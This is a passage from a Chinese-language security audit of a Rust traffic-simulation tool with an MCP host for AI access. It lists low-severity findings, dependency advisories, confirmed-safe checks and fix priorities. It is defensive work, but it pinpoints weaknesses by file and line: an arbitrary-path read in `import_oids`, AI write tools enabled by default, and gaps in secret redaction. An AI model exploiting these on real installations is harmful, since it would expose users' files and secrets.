- **L-8 `Mutex::lock().unwrap()` 35 处**（`core/logbus.rs:64-71`、`core/stats.rs:31-32`、`state.rs:1816/1847/1893`、`probe/tls.rs:719/725` 等）：一处持锁 panic 中毒后所有 `log_*!` 调用 panic（叠加 H-2 放大）。项目已有正面范例 `core/util.rs:16`。修复：统一 `unwrap_or_else(|e| e.into_inner())`。
- **L-9 `HighResTimer` 死代码**（`core/timer.rs:18-50`）：全仓无实例化（仅 `changelog.rs:358` 发布说明提及），`timeBeginPeriod(1)` 实际从未调用。修复：真正持有或删模块并更正 changelog。
- **L-10 `panic.log` 无轮转 + 兜底 panic 刷屏**（`main.rs:452-469` 每 500 ms `catch_unwind`，注释称 resize 时「命中概率很高」；`main.rs:1086-1111` 每次追加写、无大小检查）。修复：限速去重 + 纳入 5 MB 轮转。
- **L-11 SNMPv1 GetRequest 分支相同**（`snmp/agent.rs:283-288`）：`if version == 0 { NoSuchObject } else { NoSuchObject }`（clippy `if_same_then_else`）；v1 缺条目应返回 `error_status=2 (noSuchName)`。修复：补 v1 语义。
- **L-12 oidgen counter64 上下界颠倒**（`snmp/oidgen.rs:104-108`）：`lo = min.parse().unwrap_or(0)`、`hi = max…max(lo)`，但 `gen_range(lo..=hi.min(u64::MAX/2))`——`min > u64::MAX/2` 时上限小于下限（debug panic；release 行为取决于 rand 0.8 内部实现，**待核实**）。修复：`lo = lo.min(u64::MAX/2)`。
- **L-13 `import_oids` 任意路径读**（`mcp_host.rs:1644-1652`）：`read_to_string(p)` 无扩展名/目录限制；只回传条数与 serde 错误，无法逐字外泄，但可探测文件存在性/结构。修复：限 `.json` 且限定目录。
- **L-14 `data_root()` 每次写 `.write_test`**（`core/util.rs:120-151`）：`config_path` 每次经 `data_root()`，探测失败即静默切到 `%USERPROFILE%\DataSimulator`；杀软/权限瞬时失败会让 `--mcp` 与界面看到不同目录。修复：`OnceLock` 缓存；失败写明确日志。
- **L-15 `record_access.detail` 不脱敏**（`core/mcp/mod.rs:239-251`）：仅 `args` 过 `redact`；H-4 的泄露即经此路径。修复：`detail` 也脱敏。
- **L-16 两套脱敏规则不一致**（`core/mcp/mod.rs:285-306` 子串 vs `core/mcp/answers.rs:320-347` 精确键名）：已核对现有落盘字段**均被覆盖**，但新增 `token`/`apiKey` 等会默认外泄，且无表驱动单测（`answers.rs:480-493` 未覆盖 `config_section`）。修复：合并为一份敏感键常量 + 子串匹配，补单测。
- **L-17 `decode_oid` 累加器回绕**（`snmp/ber.rs:438-459`）：超长子标识 `acc << 7` 静默回绕；未闭合 continuation 被忽略。修复：限制剩余字节或检查溢出。
- **L-18 依赖公告**：见第 4 节。无「Windows 目标上可直接利用」的漏洞；跟踪 `gm-tlcp` 上游 `rsa`/`crypto-bigint` 升级，`rustls-pemfile` 可迁移进 `rustls-pki-types`。
- **L-19 `ai_access` 默认开启 + 27 写工具开箱即用**（`core/settings.rs:20-48`、`main.rs:349-355`）：`settings.json` 不存在时默认 `false`，但启动即被 `apply_ai_access_default()` 翻为 `true` 并写盘——用户从未点过开关时 H-6/H-7/H-8 全部可用。属既定产品行为；建议首次自动开启时给一次性提示，或把写工具拆成第二道开关。
- **L-20 `get_config` 返回绝对路径**（`core/mcp/answers.rs:350-374`）：`log_file`/`engine_path`/`manual` 等原样返回，与 `answers.rs:1-7` 注释「路径只给 data\ 相对标识」不符。仅提示，随文档统一。
- **L-21 tokio runtime 仅 2 worker**（`main.rs:151-159`）：承载全部发送/订阅/SNMP 任务；高并发/高 EPS 下可能成为吞吐瓶颈。建议按核数 `clamp(2, 8)`。

---

## 4. 依赖与第三方组件

对 `Cargo.lock` 中 889 个 registry 依赖做 OSV（crates.io，含 RustSec 公告）批量查询，9 个包命中：

| 包 | 版本 | 公告 | 性质 | Windows 目标引入路径 | 评估 |
|---|---|---|---|---|---|
| `rsa` | 0.9.10 | RUSTSEC-2023-0071 / GHSA-c38w-74pg-36hr（Marvin 攻击，CVSS 3.1 5.9） | 定时侧信道泄露私钥 | `gm-tlcp 0.8.1`（`[dependencies.rsa]` 非可选） | datasim 只用 `TlcpConnector`（客户端、SM2 套件），未走 `rsa_decryptor`（RSA 密钥交换解密在 acceptor 侧），**当前路径不可利用**；未来做 TLCP RSA 服务端需升 0.10+ |
| `crypto-bigint` | 0.5.5 | RUSTSEC-2026-0387（修复于 0.7.6） | 恒定时间实现存在定时变异 | `elliptic-curve → sm2 / gm-crypto / gm-tlcp` | SM2 私钥运算理论定时面；测试工具风险低；升级受 `elliptic-curve 0.13` 约束，需整体升 `sm2`/`gm-crypto`/`gm-tlcp` |
| `chrono` | 0.4.46 | RUSTSEC-2026-0543 | **unmaintained**（无已知漏洞） | 直接依赖 + `rskafka` | 仅用于时间戳/格式化 |
| `rustls-pemfile` | 2.2.0 | RUSTSEC-2025-0134 | **unmaintained**（已并入 `rustls-pki-types`） | 直接依赖（`syslog/tlsutil.rs` 解析 CA PEM） | 可迁移到 `PemObject` |
| `ttf-parser` | 0.25.1 | RUSTSEC-2026-0192 | **unmaintained** | 直接依赖 + `gpui 0.3.0` | 无已知漏洞 |
| `paste` | 1.0.15 | RUSTSEC-2024-0436 | **unmaintained**（proc-macro） | `gpui-component` | 编译期，无运行风险 |
| `zbus_names` / `zvariant` / `zvariant_derive` | 4.3.5 / 5.15.1 | RUSTSEC-2026-0371/0370/0372 | **unmaintained** | 不在 Windows 目标依赖图（`cargo tree --target x86_64-pc-windows-gnu` 无输出） | 无影响 |

---

## 5. 已核查无问题（正面确认）

| 项 | 依据 |
|---|---|
| `unsafe` / FFI（5 处） | `core/timer.rs:10-15`、`main.rs:1145-1162` 的 FFI 签名与 `extern "system"` 全部正确；`GetLastError()` 紧跟 `CreateMutexW`（中间仅指针判空）；`ERROR_ALREADY_EXISTS=183` 正确；`CreateMutexW` 句柄有意不关闭（单实例语义所需，**不要“修”**）；`wide()` 按 UTF-16 编码无截断；`FindWindowW` 返回先判空 |
| 锁纪律 | 逐点核对 `syslog/sender.rs:317-346`、`kafka/consumer.rs` 各段：MutexGuard 均在块内释放后再 `.await`；`LogBus::push` 是唯一嵌套（items → file），无反向路径，无死锁 |
| 槽位竞态与线程资源 | 三个 `Arc<Mutex<Option<Result>>>` 槽位同 UI 线程先置 flag 再派发、`poll_pages` 先判 flag 再 `take()`；`probe_all`（32 worker）/`probe_pqc`（7+1）用 `thread::scope` 强制 join；`do_handshake` 记录上限 20480、`read_exact` 处理 `Interrupted`、受 deadline 约束；`spawn_blocking` 的 `JoinError` 已转 `failed_report` |
| 手工解析器边界 | `probe/tls.rs parse_server_hello/parse_first_cert` 先判长再切、扩展循环每轮至少前进 4 字节；`probe/ssh.rs` 包长 2..=35000、`pad+1>len` 检查、`Reader` 用 `get()`、`read_line` 上限 1024；`snmp/ber.rs read_tlv` 长长度 `n<=4` 且越界 bail、无递归；`certs/mod.rs parse_cert` 私有扩展仅走 `raw.len()==2+len` 分支；`core/fields.rs rewrite_line` 字节下标切片均落在 char 边界 |
| `syslog/tlsutil.rs` 自实现 | `base64_encode`（`:103-115`）、PKCS#1→PKCS#8 包装（`:148-177`）逐字节核对正确；`to_pkcs8_pem` 遇加密私钥直接 bail，错误串无密钥材料 |
| `snmp/usm.rs` | HMAC 截断长度（MD5/SHA1=12 … SHA512=48）、口令 1 MB 展开+截断、`H(Ku‖engineID‖Ku)`、DES/AES IV 构造符合 RFC 3414/3826；客户端 salt 随机初值 + 每条 `wrapping_add(1)`、Agent 随机，无 IV 复用 |
| 脱敏覆盖 | `redact` 与 `mask_secrets` 对现有全部口令字段（嵌套 `v3`/`sasl`、数组）均命中；`kafka.json`/`kafka_consume.json` 保存前清空 `sasl.password`；口令输入框 `masked(true)`；`println!/eprintln!` 仅 2 处且无敏感内容（H-5/H-4 是绕过了脱敏函数，不在脱敏逻辑本身） |
| MCP 参数校验与一致性 | `object()` 拒未知键；`integer()` 拒负数/浮点/字符串并查上下界；`choice/opt_choice/required_choice/boolean/required_text` 边界正确；`snmp_query.v3` 子对象键白名单；`SECTIONS` 白名单无路径穿越；`NAMES` 37 项与 `list()/call()/handle_command` 一一对应；`generate_kem` name 二次净化；`export_cert` 的 id 校验防穿越；`patch_config` 每段「merge → 反序列化 →（部分段校验）→ 保存 → 再赋内存」，失败不动内存态 |
| AI 访问总开关 | `core/mcp/mod.rs:215-220` 在 `tools::call` 之前统一拦截，37 个工具（含只读）全部受限；`settings.json` 缺失/损坏回退 `AppSettings::default()`（fail-closed）；批处理里 `initialize` 被拒；`ping/tools/list` 仅吐 schema/版本 |
| 外部命令参数注入 | 全工程仅 `certs/engine.rs:38`、`certs/gen.rs:321` 两处子进程调用，均 `Command::new(program)` + `args()`（无 shell）；`-subj` 拒 `/` 与换行、整串以 `/CN=` 开头；`-addext` 整串以 `subjectAltName=` 开头；`-days` clamp；用户串只能落在同一 argv 元素内，不构成选项注入（SAN 字符未校验，最坏令 openssl 报错） |
| 配置写入与访问日志 | `core/config.rs:34-62` 临时文件 + `sync_all` + 旧文件校验后 `.bak` + `rename`；`mcp_access.jsonl` 追加写 + 2 MB 轮转，`tail_accesses` 只消费完整行 |

---

## 6. 修复优先级建议

**P0（发版前）**
1. H-1：`pad_to` / `batch_size` 上界校验 + `frame()` 兜底；
2. H-2：后台任务 `Drop` 复位 + panic 上报 logbus；
3. H-3：Avro 元素计数上限与零消耗类型拦截；
4. H-4：P12 口令走 stdin/file，`run()` 错误信息去 argv；
5. H-5：移除团体名日志/界面明文；`logbus::push` 控制字符转义；`answers::logs` 出口脱敏；
6. H-6/H-7/H-8：MCP 写工具加边界——引擎路径白名单、导出目录/扩展名白名单与禁写目录、`log_file` 限制 `data/` 或二次确认；
7. M-2：MCP 桥原子写 + 先解析后删 + 超时只删自己的命令。

**P1（近期）**
8. M-1（默认 TLS 校验提示或改默认）、M-3（命令文件残留清理）、M-4（临时私钥 RAII 清理）、M-5（子进程超时 + 探测移出渲染路径）、M-10（PendingOp 基线 + 超时口径）、M-11（`patch_config` 段级校验）、M-12（`INSTRUCTIONS` 重写）、M-13（CSV 中和）。

**P2（排期）**
9. M-6、M-7、M-8、M-9、M-14；
10. L-1、L-2、L-11、L-15、L-16 成本低顺手修；L-9/L-12/L-20 随文档修订；L-18 跟踪上游。

---

## 7. 附：clippy 与覆盖清单

### 7.1 `cargo clippy --release --offline`（37 条告警，节选分类）

| 告警类型 | 数量 | 代表位置 | 评价 |
|---|---|---|---|
| `manual_is_multiple_of` | 10 | `core/avro.rs:533`、`snmp/agent.rs:183/233`、`snmp/trap.rs:203`、`snmp/usm.rs:200/264`、`main.rs:1071` 等 | 风格 |
| `too_many_arguments` | 3 | `probe/tls.rs:360`、`state.rs:62`、`snmp/agent.rs:410` | 风格 |
| `manual_clamp` | 3 | `shell.rs:329`、`vitals.rs:23-24` | 风格 |
| `if_same_then_else` | 3 | `snmp/agent.rs:284`（见 L-11）、`snmp/agent.rs:566`、`snmp/oidgen.rs:239` | L-11 为真实逻辑缺口，其余为冗余分支 |
| `comparison involving u8::MAX` | 1 | `core/generator.rs:225`（`severity >= 255`） | 有意（255=随机标记），非 bug |
| 其余（`useless_format`、`needless_borrow`、`collapsible_if` 等） | 17 | — | 风格 |

> 无 `correctness` 级 lint；clippy 未覆盖资源上限/业务语义类问题（H-1、H-3、H-5、H-6～H-8 均靠人工审计发现）。

### 7.2 审计覆盖（60 文件 / 31,283 行，按规模前 20）

`state.rs`(2044) · `mcp_host.rs`(1846) · `probe/mod.rs`(1527) · `page_kafka.rs`(1409) · `main.rs`(1327) · `core/mcp/tools.rs`(1267) · `page_probe.rs`(1112) · `page_certs.rs`(1091) · `page_snmp.rs`(1053) · `shell.rs`(934) · `page_syslog.rs`(916) · `probe/tls.rs`(899) · `page_agent.rs`(808) · `pages.rs`(807) · `core/avro.rs`(793) · `forms.rs`(765) · `certs/gen.rs`(743) · `snmp/client.rs`(657) · `snmp/agent.rs`(631) · `snmp/ber.rs`(602) · `core/template.rs`(595) · `certs/mod.rs`(503) · …（其余 38 个文件全部纳入审阅）

### 7.3 审计方法学说明

- **已验证**：主审亲自 Read 确认 `文件:行号` 与代码路径的条目（汇总表「复核」列）；子审阅实测项（H-3 Avro 复现、L-1 边界计算）已在正文注明。
- **未验证/推断**：H-2 的「tokio 吞 panic 后 worker 继续」为 Rust/tokio 既定行为；M-10 的「合法 SNMP 配置必然超时」按 `timeout_ms × (retries+1) > 30 s` 推演；L-12 的 release 行为取决于 rand 0.8 内部实现；L-18 的可利用性基于 `cargo tree --target x86_64-pc-windows-gnu` 引入路径判断，未做动态验证。
